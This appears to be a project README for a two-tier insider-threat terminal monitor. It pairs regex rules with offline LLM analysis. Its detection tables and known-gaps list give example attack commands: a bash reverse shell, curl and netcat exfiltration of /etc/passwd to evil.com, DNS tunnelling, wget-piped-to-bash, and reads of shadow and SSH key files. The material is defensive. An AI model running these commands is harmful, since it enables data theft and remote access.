# Real-Time Terminal Monitoring (RTT)

A two-tier terminal command monitoring system for detecting insider threats — both intentional and accidental. Combines real-time rule-based detection with offline LLM analysis to catch threats that regex alone would miss.

## Architecture

```
┌─────────────┐  ┌─────────────┐  ┌─────────────┐
│  Terminal 1  │  │  Terminal 2  │  │  Terminal N  │
│  (bash)      │  │  (bash)      │  │  (bash)      │
└──────┬───────┘  └──────┬───────┘  └──────┬───────┘
       │ DEBUG trap +      │                 │
       │ PROMPT_COMMAND     │                 │
       └──────────┬────────┴─────────────────┘
                  ▼
         ┌────────────────┐
         │  rtt_hook.sh   │  (sourced in .bashrc, logs every command)
         └───────┬────────┘
                 │
        ┌────────┴────────┐
        ▼                 ▼
┌──────────────┐  ┌──────────────────┐
│ Tier 1:      │  │ Central Log      │
│ Rule Engine  │  │ ~/.rtt/logs/     │
│ (per-cmd,    │  │ commands.jsonl   │
│  ~50ms)      │  │ alerts.jsonl     │
└──────┬───────┘  └───────┬──────────┘
       │ alert if match    │ batch read
       ▼                   ▼
┌──────────────┐  ┌──────────────────┐
│ Terminal     │  │ Tier 2: Offline  │
│ Alert        │  │ LLM Analysis     │
│ (stderr)     │  │ (Claude API)     │
└──────────────┘  └───────┬──────────┘
                          │ generates new YAML rules
                          ▼
                  ┌──────────────────┐
                  │ ~/.rtt/rules/    │
                  │ llm_generated/   │
                  └──────────────────┘
                    ↑ loaded on next command
```

**Tier 1** runs synchronously on every command (~50ms). It catches known-bad patterns immediately and alerts in the terminal.

**Tier 2** runs offline (on-demand or via cron). It sends session command histories to Claude, which identifies suspicious patterns that individual rules miss — like benign commands that are suspicious in sequence — and generates new YAML rules that feed back into Tier 1.

## What Gets Detected

### Single-Command Detections (Tier 1)

| Severity | Category | Example | Rule ID |
|----------|----------|---------|---------|
| CRITICAL | Credential access | `cat /etc/shadow` | `cred_shadow_read` |
| CRITICAL | Defense evasion | `history -c` | `evasion_history_clear` |
| CRITICAL | Log tampering | `rm /var/log/syslog` | `evasion_log_tamper` |
| CRITICAL | Reverse shell | `bash -i >& /dev/tcp/...` | `reverse_shell_bash` |
| CRITICAL | Reverse shell | `python3 -c '...socket...connect'` | `reverse_shell_python` |
| HIGH | Data exfiltration | `curl -d @/etc/passwd http://evil.com` | `exfil_curl_post_file` |
| HIGH | Data exfiltration | `nc host 4444 < /etc/passwd` | `exfil_nc_file` |
| HIGH | Credential theft | `cat .ssh/id_rsa` | `cred_ssh_key_exfil` |
| HIGH | Network scanning | `nmap 192.168.1.0/24` | `recon_network_scan` |
| MEDIUM | DNS tunneling | `dig $(cat data).evil.com` | `exfil_dns_tunnel` |
| MEDIUM | Secret harvesting | `env \| grep SECRET` | `cred_env_secrets` |
| MEDIUM | Persistence | `crontab -e` | `persist_crontab_edit` |
| MEDIUM | Persistence | `echo 'x' >> ~/.bashrc` | `persist_bashrc_modify` |
| MEDIUM | Credential search | `grep -r 'password' /etc` | `recon_credential_search` |
| LOW | User enumeration | `cat /etc/passwd` | `recon_passwd_enum` |

### Sequence Detections (Tier 1)

These fire when multiple commands appear in order within a session window:

| Severity | Step 1 (Recon) | Step 2 (Action) | Rule ID |
|----------|---------------|-----------------|---------|
| HIGH | `grep -r password`, `find ... secret` | `curl`, `scp`, `nc` | `seq_recon_then_exfil` |
| MEDIUM | `whoami`, `id`, `cat /etc/passwd` | `sudo`, `su -` | `seq_privesc_attempt` |

### Known Gaps (Tier 2's Job)

These are intentionally **not** caught by Tier 1 rules — they require contextual analysis:

- Commands that are individually benign but suspicious in sequence (e.g., `whoami` → `ls /home` → `cat .ssh/id_rsa` → `curl ...`)
- Slow exfiltration spread across multiple sessions
- Living-off-the-land techniques using only standard tools
- Context-dependent risk (e.g., `scp` is normal for a dev, suspicious from a finance user)
- Encoded/obfuscated commands (`echo dGVzdA== | base64 -d | bash`)
- Download-and-execute patterns (`wget http://evil.com/shell.sh | bash`)

## Project Structure

```
├── hooks/
│   └── rtt_hook.sh              # Bash hook (source in .bashrc)
├── bin/
│   ├── rtt_evaluate.py          # Tier 1: real-time rule engine
│   ├── rtt_analyze.py           # Tier 2: offline LLM analysis
│   ├── rtt_search.py            # Cross-session search CLI
│   └── rtt_benchmark.py         # Detection benchmark
├── rules/
│   └── default_rules.yaml       # 17 starter detection rules
├── web/                         # Web dashboard
│   ├── app.py                   # FastAPI server
│   ├── Dockerfile               # Monitored sandbox container
│   ├── docker-compose.yml
│   ├── build.sh                 # Rebuild container
│   ├── run.sh                   # Start everything
│   └── static/
│       ├── index.html           # xterm.js terminal + dashboard
│       └── style.css
├── install.sh                   # Local install script
└── requirements.txt             # Python deps (pyyaml, anthropic)
```

## Quick Start

### Web Dashboard (Docker)

```bash
cd web
./build.sh    # build the sandbox container
./run.sh      # start the web server
```

Open http://localhost:8000 — monitored terminal on the left, live alerts + rules on the right.

### Local Install (on your machine)

```bash
./install.sh          # creates ~/.rtt/, copies rules, hooks into .bashrc
source ~/.bashrc      # activate monitoring
```

### CLI Tools

```bash
# Search command history
bin/rtt_search.py "curl"                    # keyword search
bin/rtt_search.py -r "curl.*-d.*@"          # regex search
bin/rtt_search.py -s 12345                  # by session ID
bin/rtt_search.py --cross-session "passwd"  # correlate across sessions

# Run offline LLM analysis
export ANTHROPIC_API_KEY=sk-...
bin/rtt_analyze.py --hours 24               # analyze last 24h
bin/rtt_analyze.py --dry-run                # preview prompt without calling API

# Run detection benchmark
bin/rtt_benchmark.py --include-benign -v    # test rules against attack scenarios
```

## Rule Format

Rules are YAML files in `~/.rtt/rules/`. Single-pattern rules use regex matching; sequence rules look for ordered patterns within a session window.

```yaml
# Single pattern
- id: my_rule
  description: "What this detects"
  pattern: "regex_pattern_here"
  severity: high          # low | medium | high | critical
  tags: [exfiltration]

# Sequence (multi-step)
- id: my_sequence_rule
  description: "Detects A followed by B"
  type: sequence
  sequence_patterns:
    - "first_pattern"
    - "second_pattern"
  window: 10              # check last N commands
  severity: high
  tags: [exfiltration, sequence]
```

LLM-generated rules are saved to `~/.rtt/rules/llm_generated/` and automatically loaded on the next command evaluation.

## Benchmark Results

Last run: **96.6% detection rate** on malicious scenarios, **0% false positives** on benign workflows.

| Difficulty | Detection Rate | Notes |
|-----------|---------------|-------|
| Easy | 100% | Obvious malicious commands |
| Medium | 100% | Common attack patterns |
| Hard | Partial | Living-off-the-land, subtle recon — designed for Tier 2 |
